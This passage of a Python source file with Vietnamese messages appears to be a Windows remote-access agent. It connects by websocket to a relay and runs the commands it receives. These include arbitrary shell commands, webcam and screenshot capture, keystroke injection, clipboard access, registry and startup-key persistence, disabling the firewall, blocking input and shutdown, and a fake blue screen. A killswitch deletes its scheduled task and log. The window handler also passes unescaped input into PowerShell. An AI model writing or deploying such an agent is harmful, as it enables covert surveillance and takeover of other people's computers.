    return {"ok": True, "result": f"Mouse {arg}"}


async def do_admin_check(arg: str) -> dict:
    return {"ok": True, "result": "ADMIN" if is_admin() else "USER"}


async def do_window(arg: str) -> dict:
    parts = arg.split(" ", 1)
    mode = parts[0].lower()
    kw = parts[1] if len(parts) > 1 else ""
    ps = f"""
Get-Process | Where-Object {{$_.MainWindowTitle -ne ''}} | ForEach-Object {{
    $t = $_.MainWindowTitle
    if ('{kw}' -eq '' -or $t -like '*{kw}*') {{
        if ('{mode}' -eq 'list') {{ "$($_.Name) | $($_.Id) | $t" }}
        elseif ('{mode}' -eq 'focus') {{ (New-Object -ComObject WScript.Shell).AppActivate($_.Id) }}
        elseif ('{mode}' -eq 'close') {{ $_.CloseMainWindow() | Out-Null }}
    }}
}}"""
    return {"ok": True, "result": run_ps(ps) or f"window {mode} {kw}"}


async def do_startup(arg: str) -> dict:
    key = r"Software\Microsoft\Windows\CurrentVersion\Run"
    if arg.strip().lower() == "list":
        lines = []
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key) as k:
            for i in range(winreg.QueryInfoKey(k)[1]):
                n, v, _ = winreg.EnumValue(k, i)
                lines.append(f"{n} = {v}")
        return {"ok": True, "result": "\n".join(lines) or "(trống)"}
    parts = arg.split("|")
    if parts[0] == "add" and len(parts) == 3:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key, 0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, parts[1], 0, winreg.REG_SZ, parts[2])
        return {"ok": True, "result": f"Thêm startup {parts[1]}"}
    if parts[0] == "remove" and len(parts) == 2:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key, 0, winreg.KEY_SET_VALUE) as k:
            winreg.DeleteValue(k, parts[1])
        return {"ok": True, "result": f"Xóa startup {parts[1]}"}
    return {"ok": False, "error": "Sai cú pháp"}


async def do_service(arg: str) -> dict:
    parts = arg.split(" ", 1)
    mode = parts[0].lower()
    name = parts[1] if len(parts) > 1 else ""
    if mode == "list":
        rc, out, err = await run_subprocess_timeout("sc query state= all", 10)
        return {"ok": True, "result": out[:3900] or err}
    if mode in ("start", "stop"):
        rc, out, err = await run_subprocess_timeout(f"sc {mode} {name}", 15)
        return {"ok": rc == 0, "result": out + err}
    return {"ok": False, "error": "list | start <tên> | stop <tên>"}


async def do_firewall(arg: str) -> dict:
    mode = arg.strip().lower()
    if mode in ("off", "on"):
        rc, out, err = await run_subprocess_timeout(f"netsh advfirewall set allprofiles state {mode}", 10)
        return {"ok": rc == 0, "result": out + err}
    return {"ok": False, "error": "on | off"}


async def do_registry(arg: str) -> dict:
    parts = arg.split("|")
    if len(parts) < 3:
        return {"ok": False, "error": "Sai cú pháp"}
    hive = {"HKLM": winreg.HKEY_LOCAL_MACHINE, "HKCU": winreg.HKEY_CURRENT_USER}.get(parts[1].upper())
    if hive is None:
        return {"ok": False, "error": "Hive không hợp lệ"}
    try:
        if parts[0] == "get":
            vn = parts[3] if len(parts) > 3 else ""
            with winreg.OpenKey(hive, parts[2]) as k:
                v, _ = winreg.QueryValueEx(k, vn)
            return {"ok": True, "result": f"{vn} = {v}"}
        if parts[0] == "set" and len(parts) == 5:
            with winreg.OpenKey(hive, parts[2], 0, winreg.KEY_SET_VALUE) as k:
                winreg.SetValueEx(k, parts[3], 0, winreg.REG_SZ, parts[4])
            return {"ok": True, "result": f"Đã ghi {parts[3]}"}
        return {"ok": False, "error": "Sai cú pháp"}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_user(arg: str) -> dict:
    rc, out, err = await run_subprocess_timeout("net user", 10)
    return {"ok": True, "result": out or err}


async def do_network(arg: str) -> dict:
    rc, out, err = await run_subprocess_timeout("ipconfig /all", 10)
    return {"ok": True, "result": (out or err)[:3900]}


async def do_media(arg: str) -> dict:
    key_map = {"play": 0xB3, "pause": 0xB3, "next": 0xB0, "prev": 0xB1, "stop": 0xB2}
    cmd = arg.lower().strip()
    if cmd not in key_map:
        return {"ok": False, "error": "play|pause|next|prev|stop"}
    vk = key_map[cmd]
    ctypes.windll.user32.keybd_event(vk, 0, 0, 0)
    ctypes.windll.user32.keybd_event(vk, 0, 2, 0)
    return {"ok": True, "result": f"Media: {cmd}"}


async def do_killswitch(arg: str) -> dict:
    subprocess.run(["schtasks", "/Delete", "/TN", TASK_NAME, "/F"], capture_output=True)
    try:
        LOG_FILE.unlink(missing_ok=True)
    except Exception:
        pass
    os._exit(0)


HANDLERS = {
    "open": do_open, "cmd": do_cmd, "notify": do_notify, "msgbox": do_msgbox,
    "screenshot": lambda a="": do_screenshot(), "live": lambda a="": do_screenshot(),
    "desktop": lambda a="": do_desktop(), "lock": lambda a="": do_lock(),
    "shutdown": do_shutdown, "update": do_update,
    "volume": do_volume, "brightness": do_brightness,
    "sleep": lambda a="": do_sleep(a), "hibernate": lambda a="": do_hibernate(a),
    "restart_explorer": lambda a="": do_restart_explorer(a),
    "upload": do_upload, "list": do_list,
    "kill": do_kill, "process": lambda a="": do_process(a),
    "info": lambda a="": do_info(a), "ping": do_ping,
    "battery": lambda a="": do_battery(a), "wifi": lambda a="": do_wifi(a),
    "webcam": lambda a="": do_webcam(a), "wallpaper": do_wallpaper,
    "speak": do_speak, "beep": lambda a="": do_beep(a),
    "type": do_type, "key": do_key, "mouse": do_mouse,
    "admin_check": lambda a="": do_admin_check(a),
    "window": do_window, "startup": do_startup,
    "service": do_service, "firewall": do_firewall,
    "registry": do_registry, "user": lambda a="": do_user(a),
    "network": lambda a="": do_network(a), "media": do_media,
    "killswitch": do_killswitch, "panic": do_killswitch,
    "unstart": do_unstart,
    "read": do_read, "write": do_write, "append": do_append, "edit": do_edit,
    "blockweb": do_blockweb, "unblockweb": do_unblockweb,
    "abort": do_abort, "top": do_top, "clipboard": do_clipboard,
    "log_view": do_log_view, "schedule": do_schedule, "input_block": do_input_block,
    "block_shutdown": do_block_shutdown,
    "unblock_shutdown": do_unblock_shutdown,
    "uac_shutdown": do_uac_shutdown,
    "fake_bsod_on": do_fake_bsod_on,
    "fake_bsod_off": do_fake_bsod_off,
}


async def run():
    url = f"{RELAY_URL}?token={AGENT_TOKEN}"
    while True:
        try:
            async with websockets.connect(url, ping_interval=20, ping_timeout=20) as ws:
                log_info(f"CONNECTED to {RELAY_URL}")
                async for raw in ws:
                    msg = json.loads(raw)
                    action = msg.get("action")
                    arg = msg.get("arg", "")
                    log_info(f"{action} :: {arg}")
                    h = HANDLERS.get(action)
                    if not h:
                        data = {"ok": False, "error": f"unknown action: {action}"}
                    elif action == "unstart":
                        data = await do_unstart(arg)
                    else:
                        try:
                            task = asyncio.create_task(asyncio.wait_for(h(arg), timeout=CMD_TIMEOUT))
                            globals()["CURRENT_TASK"] = task
                            data = await task
                        except asyncio.CancelledError:
                            data = {"ok": False, "error": "Đã dừng bởi /unstart"}
                        except asyncio.TimeoutError:
                            data = {"ok": False, "error": f"Timeout ({CMD_TIMEOUT}s)"}
                        except Exception as e:
                            data = {"ok": False, "error": str(e)}
                        finally:
                            globals()["CURRENT_TASK"] = None
                    await ws.send(json.dumps({"id": msg["id"], "data": data}))
        except Exception as e:
            log_err(f"disconnected: {e}, retry in 3s")
            await asyncio.sleep(3)


if __name__ == "__main__":
    try:
        asyncio.run(run())
    except KeyboardInterrupt:
        sys.exit(0)
